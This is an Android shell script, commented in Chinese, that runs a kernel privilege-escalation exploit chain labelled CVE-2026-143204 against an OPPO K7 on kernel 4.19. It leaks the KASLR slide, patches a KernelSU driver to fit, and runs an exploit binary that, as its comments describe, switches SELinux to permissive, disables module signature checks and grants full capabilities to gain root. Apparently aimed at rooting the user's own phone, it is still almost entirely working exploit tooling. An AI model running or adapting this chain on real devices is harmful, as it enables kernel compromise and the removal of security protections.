#!/system/bin/sh
# ============================================================
# CVE-2026-143204 · OPPO K7（PCLM50，内核 4.19.157-perf+）
# 由 chain.sh 以 shell(uid2000) 身份调用：cve143204-k7-run.sh <KSU_DIR>
#
# ksu_root 单进程完成全部阶段（源码见 OQQOk7-RouTe/work/ksu_root.c）：
#   perm    143204 写 selinux_state.enforcing 1->0（Permissive）
#   sig     143204 写 sig_enforce Y->N
#   cap     143204 写 cred->cap_effective -> 0xffffffff
#   handoff 按 slide 打补丁的 4.19 驱动 finit_module + KSU su_compat
#
# 工作目录固定 /data/local/tmp/ksuwork（ksu_root 内写死）。无论成功还是
# 未命中，进程都会挂起并持有 race 描述符：绝不能 kill；未命中即视为本次
# 开机失败，只能手动重启后再试。
# ============================================================
set -u
KSU=${1:-/data/local/tmp/winpad-ksu}
HB=/data/local/tmp/winpad-hb/cve143204
W=/data/local/tmp/ksuwork
KERNEL=$(uname -r)
LOG=/data/local/tmp/cve143204-k7.log
P2OK=$W/p2_done
P2FAIL=$W/p2_fail

mkdir -p "$W" 2>/dev/null
rm -f "$LOG"

say() { echo "[143204-k7] $*"; }
fail() { say "$*"; echo "FLOW_RESULT=FAIL"; exit 1; }
need_reboot() {
  say "$*"
  say "已保留隔离现场（不结束 ksu_root 进程，避免关闭遗留描述符触发内核崩溃）"
  say "本应用不会自动重启：请手动重启设备后再试"
  echo "REBOOT_REQUIRED=1" > "$LOG"
  echo "FLOW_RESULT=REBOOT_REQUIRED"
  exit 3
}

# 上一轮失败后 ksu_root 会 quarantine 在 pause() 里：绝不能碰它，
# 直接拒绝本次执行（它持有的描述符是防止内核崩溃的关键）。
LEFTOVER=""
for p in /proc/[0-9]*; do
  c=$(cat "$p/comm" 2>/dev/null)
  case "$c" in
    ksu_root) LEFTOVER="ksu_root(${p#/proc/})"; break ;;
  esac
done
[ -z "$LEFTOVER" ] || need_reboot "检测到残留的 143204 提权进程：$LEFTOVER"

[ -x "$HB/ksu_root" ] || fail "套件不完整：缺少 ksu_root"
[ -x "$KSU/ko_patch" ] || fail "套件不完整：缺少 ko_patch"
[ -r "$KSU/ksu-template.ko" ] || fail "套件不完整：缺少 4.19 驱动"
[ -x "$KSU/ksud" ] || fail "套件不完整：缺少 ksud"
[ -r "$KSU/syms.txt" ] || fail "套件不完整：缺少符号表"

rm -f "$W"/pwn_started "$W"/pwn_perm_state "$W"/pwn_sig_state \
      "$W"/pwn_cap_state "$P2OK" "$P2FAIL" "$W"/slide.txt "$W"/su_child.log

cp -f "$KSU/ksu-template.ko" "$W/ksu-raw.ko" || fail "准备驱动失败"
cp -f "$KSU/ksud" "$W/ksud-official" || fail "准备 ksud 失败"
cp -f "$KSU/syms.txt" "$W/syms.txt" || fail "准备符号表失败"
cp -f "$KSU/ko_patch" "$W/ko_patch" || fail "准备 ko_patch 失败"
cp -f "$HB/ksu_root" "$W/ksu_root" || fail "准备 ksu_root 失败"
chmod 755 "$W/ko_patch" "$W/ksu_root" 2>/dev/null

cd "$W" || fail "进入工作目录失败"
RUN_ID=$(( $(date +%s) % 90000 + 100 ))
say "内核 $KERNEL，run_id=$RUN_ID"

say "Phase 1/3：泄漏 KASLR slide"
./ksu_root slide "$RUN_ID" 1 >/dev/null 2>&1
SLIDE=$(cat "$W/slide.txt" 2>/dev/null | tr -d ' \r\n')
case "$SLIDE" in
  0x*) : ;;
  *) SLIDE="" ;;
esac
[ -n "$SLIDE" ] || fail "KASLR slide 泄漏失败（日志 $W/ksu_root_slide_$RUN_ID.log）"
say "slide=$SLIDE"

say "Phase 2/3：按 slide 打补丁 4.19 驱动"
OUT=$(./ko_patch ksu-raw.ko ksu-patched.ko syms.txt "$SLIDE" "$KERNEL" 2>&1)
BLINE=$(printf '%s\n' "$OUT" | grep -E 'PATCHED=' | tail -1)
say "ko_patch：${BLINE:-$OUT}"
case "$OUT" in
  *MISSING=0*) : ;;
  *) fail "ko_patch 失败：${BLINE:-$OUT}" ;;
esac
[ -s "$W/ksu-patched.ko" ] || fail "ko_patch 未生成 ksu-patched.ko"

say "Phase 3/3：143204 提权 -> finit_module 加载驱动（约 30-60 秒）"
setsid ./ksu_root pwn "$RUN_ID" 40 > "$W/worker_pwn_$RUN_ID.out" 2>&1 </dev/null &
PID=$!

P2=0
j=0
while [ "$j" -lt 300 ]; do
  if [ -s "$P2OK" ]; then P2=1; break; fi
  if [ -s "$P2FAIL" ]; then break; fi
  if ! kill -0 "$PID" 2>/dev/null; then break; fi
  sleep 1
  j=$((j + 1))
done

if [ "$P2" != 1 ]; then
  say "Phase 3 未完成（日志 $W/worker_pwn_$RUN_ID.out）：$(tail -c 400 "$W/worker_pwn_$RUN_ID.out" 2>/dev/null | tr '\n' ' ')"
  need_reboot "143204 未完成驱动加载"
fi
say "p2_done：$(cat "$P2OK" 2>/dev/null)"

say "SELinux=$(getenforce 2>/dev/null)"
SUD=$(/system/bin/su -c 'id' 2>/dev/null)
if printf '%s' "$SUD" | grep -q 'uid=0'; then
  say "su 验证通过：$SUD"
else
  say "提示：驱动已加载，但当前 shell 调用 su 未通过，请在 KernelSU 管理器中确认"
fi
say "临时 Root：重启后失效；禁止执行 ksud unload，也请勿强杀 ksu_root"
exit 0
